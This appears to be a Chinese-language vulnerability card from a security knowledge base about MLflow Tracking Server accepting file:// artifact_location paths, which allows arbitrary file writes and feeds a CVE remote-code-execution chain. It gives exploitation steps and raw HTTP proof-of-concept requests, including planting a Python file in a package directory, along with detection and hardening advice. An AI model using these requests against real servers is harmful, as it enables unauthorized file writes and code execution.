---
id: web-python-mlflow-artifact-location-file-scheme-arbitrary-dir-write
title: MLflow artifact_location 接受 file:// 任意本地目录：create_experiment 只拦 runs:/，create_run 自动派生 <run_id>/artifacts，upload-artifact 只校验相对路径并自动 mkdir，可向服务进程可写目录写入任意文件（CVE-2026-116692 链路上游）
type: scenario
domain: web
path: web/python
technique: mlflow-artifact-location-file-scheme-arbitrary-dir-write
tags:
- python
- mlflow
- artifact-upload
- artifact-location
- local-file-write
- path-boundary
- file-upload
- cve-2026-116692
- ai-ml-platform
cve:
- CVE-2026-116692
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 'MLflow 3.12.0rc0 至 < 3.17.0（CVE-2026-116692 影响范围，v3.17.0 修复 #25906）；v3.17.0 的 Experiment artifact_location 仍允许 file:// 本地目录，依赖运行权限/只读包目录兜底'
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:29:00+08:00'
  notes: '已对照原文与图 18/19/24/26 核对：CVE-2026-116692、GHSA-26p8-2jq9-3vq9、影响范围 3.12.0rc0 至 < 3.17.0、修复 PR #25906/commit a732443e、机制、步骤与实测输出一致；上游 v3.17.0 仍允许 file:// artifact_location 已在 affected_versions 注明。'
url: /docs/web/python/web-python-mlflow-artifact-location-file-scheme-arbitrary-dir-write/
draft: false
kb_aliases:
- CVE-2026-116692
- GHSA-26p8-2jq9-3vq9
- MLflow artifact_location file://
- MLflow 任意目录写入
- mlflow upload-artifact 任意目录
- Experiment artifact_location 本地路径
- MLflow LocalArtifactRepository mkdir
- artifact_location 只拦 runs:/
- MLflow 上传 artifact 落盘
---

## 一句话结论

MLflow Tracking Server 的 Experiment 创建接口接受调用方指定的 `artifact_location`：`_validate_experiment_artifact_location()` 只拒绝 `runs:` 前缀（另排除 fragment/query），`file://...` 本地路径原样入库；随后 `runs/create` 在该路径下自动派生 `<run_id>/artifacts`，`POST /ajax-api/2.0/mlflow/upload-artifact` 只做相对路径校验（`verify_artifact_path` / `validate_path_within_directory`），`LocalArtifactRepository._get_or_create_artifact_dir()` 还会 `mkdir` 建目录，于是默认无认证的调用方可以把任意内容写到服务进程有写权限的任意目录（实测落盘 `/tmp/mlflow-boundary-demo/<run_id>/artifacts/marker.txt`；也正是 CVE-2026-116692 把 `oob_poc.py` 写进 `mlflow.genai.scorers.ragas` 包目录的上游原语）。

## 原理

- **入口与校验**：`POST /api/2.0/mlflow/experiments/create` → `_validate_storage_location_uri` → `_validate_experiment_artifact_location(artifact_location)`（`mlflow/utils/validation.py:737-743`），唯一前缀判断是 `artifact_location.startswith("runs:")` 时抛 `INVALID_PARAMETER_VALUE`（"Artifact location cannot be a runs:/ URI."）；不限制 scheme，不要求本地路径位于某个 artifact 根目录之下。
- **入库与派生**：`SqlAlchemyStore.create_experiment`（`sqlalchemy_store.py:579-592`）把路径原样存库；`create_run`（`sqlalchemy_store.py:973-983`）用 `append_to_uri_path(experiment.artifact_location, run_id, SqlAlchemyStore.ARTIFACTS_FOLDER_NAME)` 派生 `artifact_uri`，如 `file:///tmp/mlflow-boundary-demo/<run_id>/artifacts`。
- **上传落盘**：`POST /ajax-api/2.0/mlflow/upload-artifact?run_uuid=<run_id>&path=marker.txt` → `LocalArtifactRepository._get_or_create_artifact_dir(artifact_path)`（`local_artifact_repo.py:76-98`）：`verify_artifact_path(artifact_path)` 后 `artifact_dir = os.path.join(self.artifact_dir, artifact_path)`，`validate_path_within_directory(self.artifact_dir, artifact_dir)`，`if not os.path.exists(artifact_dir): mkdir(artifact_dir)`；`_get_destination_artifact_path` 再对文件名做 `os.path.basename` + `_verify_artifact_file_name` + `validate_path_within_directory`。
- **为什么成立**：校验的不变量是"不跳出 `self.artifact_dir`"，而 `self.artifact_dir` 本身由调用方指定的 `artifact_location` 派生。根目录既然由调用方任意指定，相对路径校验就失去边界意义；`mkdir` 还会把不存在的目标目录建出来，因此往包目录（如 `.../dist-packages/mlflow/genai/scorers/ragas`）写文件时无需事先存在子目录。
- **实测**：① `artifact_location: "runs:/boundary-test"` → 400 `INVALID_PARAMETER_VALUE`（"Artifact location cannot be a runs:/ URI."）；② `artifact_location: "file:///tmp/mlflow-boundary-demo"` → 200 `{"experiment_id":"2"}`；③ `runs/create` 返回的 `run.info.artifact_uri` = `file:///tmp/mlflow-boundary-demo/<run_id>/artifacts`；④ `upload-artifact?run_uuid=<run_id>&path=marker.txt` 返回 200，容器内 `ls -la` 可见 `<run_id>/artifacts/marker.txt`；⑤ 攻击链复用：`artifact_location` 填 `file:///usr/local/lib/python3.12/dist-packages/mlflow/genai/scorers/ragas`，上传 `path=oob_poc.py`，文件被写进 `.../ragas/<run_id>/artifacts/oob_poc.py`。
- **权限前提**：服务端进程需对目标目录有写权限。官方 `docker/Dockerfile:1-3` 基于 `python:3.11-slim-trixie` 直接安装且未声明 `USER`，容器默认 `EUID 0`，四个 `mlflow.genai.scorers.*` 目录 `writable=True`；显式 `--user 1000:1000` 后 `writable=False`。`mlflow server` 默认 `--app-name` 为 `None`（不认证）；开启 `basic-auth` 后需具备 Experiment 创建/更新、Artifact 上传权限；开启 `--artifacts-only` 时 `_invoke_scorer_handler` 被禁用。
- **修复现状与边界**：PR #25906 / v3.17.0 修的是 Scorer 反序列化侧白名单，`Experiment artifact_location` 仍允许 `file://` 本地任意目录（文章把它列为最高优先级加固项，依赖操作系统文件权限兜底）。需靠非 root + 只读包目录 + 对象存储（`--serve-artifacts --artifacts-destination s3://...`）等部署侧加固。原文实测环境为 macOS 宿主机 + Docker 容器，路径为容器内 `dist-packages`。

## 触发条件

- 目标为 MLflow Tracking Server（原文实测 3.16.0 与 3.17.0；CVE-2026-116692 影响范围 3.12.0rc0 至 < 3.17.0）；默认不认证（`--app-name` 为 None）或攻击者具备 Experiment 创建/更新、Run 创建、Artifact 上传权限。
- 服务端使用本地文件 artifact 存储（`LocalArtifactRepository`，默认；未走 `--artifacts-only` 或对象存储）。
- 服务端进程对想写入的目标目录有写权限（容器默认 root 常见；降权/只读包目录时不可写）。
- 能访问 `/api/2.0/mlflow/experiments/create`、`/api/2.0/mlflow/runs/create`、`/ajax-api/2.0/mlflow/upload-artifact` 等接口。

## 利用步骤

1. `POST /api/2.0/mlflow/experiments/create`：`{"name":"exp-file-boundary-2","artifact_location":"file:///tmp/mlflow-boundary-demo"}` → `200 {"experiment_id":"2"}`。
2. `POST /api/2.0/mlflow/runs/create`：`{"experiment_id":"2"}` → 响应 `run.info.artifact_uri` = `file:///tmp/mlflow-boundary-demo/<run_id>/artifacts`，取 `run_id`/`run_uuid`。
3. `POST /ajax-api/2.0/mlflow/upload-artifact?run_uuid=<run_id>&path=marker.txt`（`Content-Type: text/plain`，body 为文件内容）→ 服务端 `mkdir` 并写入 `<artifact_uri>/marker.txt`。
4. 进容器核验：`ls -la /tmp/mlflow-boundary-demo/<run_id>/artifacts` 看到 `marker.txt`。
5. 攻击链延伸：把 `artifact_location` 换成可导入包目录（如 `file:///usr/local/lib/python3.12/dist-packages/mlflow/genai/scorers/ragas`），上传 `oob_poc.py`，再以 `mlflow.genai.scorers.ragas.<run_id>.artifacts.oob_poc` 调 Scorer（见关联卡）。

## PoC

```http
POST /api/2.0/mlflow/experiments/create HTTP/1.1
Host: 127.0.0.1:15000
Content-Type: application/json

{"name": "exp-file-boundary-2", "artifact_location": "file:///tmp/mlflow-boundary-demo"}
```

```http
POST /api/2.0/mlflow/runs/create HTTP/1.1
Host: 127.0.0.1:15000
Content-Type: application/json

{"experiment_id": "2"}
```

```http
POST /ajax-api/2.0/mlflow/upload-artifact?run_uuid=<run_id>&path=marker.txt HTTP/1.1
Host: 127.0.0.1:15000
Content-Type: text/plain

boundary-check-only
```

对照（被拒）：`{"name": "exp-runs-rejected", "artifact_location": "runs:/boundary-test"}` → 400 `{"error_code":"INVALID_PARAMETER_VALUE","message":"Artifact location cannot be a runs:/ URI. Given: 'runs:/boundary-test'","sqlstate":"KAM00","error_class":"INVALID_PARAMETER_VALUE"}`。

## 变体与关联

- 关联攻击卡：[[web-python-deserialization-mlflow-third-party-scorer-import-module-prefix-pep420-rce]] — 用本卡把 `.py` 写进 `mlflow.genai.scorers.*` 包目录，再由 `/ajax-api/3.0/mlflow/scorer/invoke` 反序列化 `importlib.import_module` 执行顶层代码（v3.16.0 全链 OOB 实测命中，v3.17.0 被 allow-list 拦）。
- 关联加固卡：[[defense-hardening-mlflow-scorer-deserialization-baseline-posture-check]]（非 root / 只读包目录 / 对象存储 / 认证 / 基线自检）。
- 落盘文件名细节：`<run_id>` 为服务端生成的 uuid hex；上传的 `path` 可带嵌套相对路径（仍在 artifact 根内），`../` 被 `validate_path_within_directory` 挡住；目录不存在会自动 `mkdir`。
- 边界：服务进程无写权限（`--user 1000:1000` 且包目录只读）时写不进；`runs:/` 被拒；`--artifacts-only` 会禁用 scorer invoke；真实危害取决于可写目录内是否存在可被导入/覆盖的 `.py`（原文借 Scorer 导入链实现 RCE），或可被覆盖的配置文件/脚本。
- 同仓 v3.17.0 其他入口对比：自定义装饰器 Scorer（`call_source`）被限制在独立 Job Executor 子进程（#26225）；`--serve-artifacts --artifacts-destination s3://...` 可将 artifact 移出本地文件系统。

## 检测与防御

- **修复与升级**：升级到 MLflow >= v3.17.0（PR #25906 修 Scorer 端）；注意 `artifact_location` 仍允许 `file://` 本地目录，升级不能单独解决本原语。
- **部署加固**：非 root 运行（Dockerfile 加 USER / `--user 1000:1000`、K8s `readOnlyRootFilesystem: true`），使 `mlflow.genai.scorers.*` 等包目录只读；artifact 改用对象存储（`--serve-artifacts` 配合 `--artifacts-destination s3://...`）或独立可写卷；开启 `--app-name basic-auth` 与 `--allowed-hosts`；保持 `MLFLOW_SERVER_ENABLE_CUSTOM_SCORERS=false`。
- **检测信号**：Experiment 的 `artifact_location` 指向 `file://` 且落在 `dist-packages`/`site-packages` 等代码目录（尤其 `mlflow/genai/scorers/*`）；默认包目录下出现 `<run_id>/artifacts/*.py`；create_experiment → create_run → upload-artifact 短时间连续调用且文件名可疑（`.py`/`.pth`）。
- **基线自检**：用 `check_mlflow_posture.py` 定期检查版本 >= 3.17.0、EUID != 0、四个 scorer 包目录 `writable=False`、`MLFLOW_SERVER_ENABLE_CUSTOM_SCORERS=false`。
